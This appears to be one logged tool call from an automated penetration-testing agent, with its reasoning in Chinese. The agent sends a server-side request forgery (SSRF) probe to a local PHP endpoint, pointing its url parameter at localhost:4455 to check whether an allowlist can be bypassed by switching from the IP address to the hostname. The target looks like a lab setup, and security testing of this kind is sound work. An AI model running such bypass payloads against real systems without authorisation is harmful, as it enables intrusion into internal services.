# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 先测 localhost host 变体是否被白名单按主机名处理

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察 localhost host 变体是否放行，随后测 data 字段透传","directly_call_identifier":"ssrf_host_variant_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://localhost:4455/sku_process?data=VAL456","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"先测 localhost host 变体是否被白名单按主机名处理","identifier":"ssrf_host_variant_probe","next_movements":[{"id":"ssrf_post_bypass_1_3_3","op":"doing"}]}
```

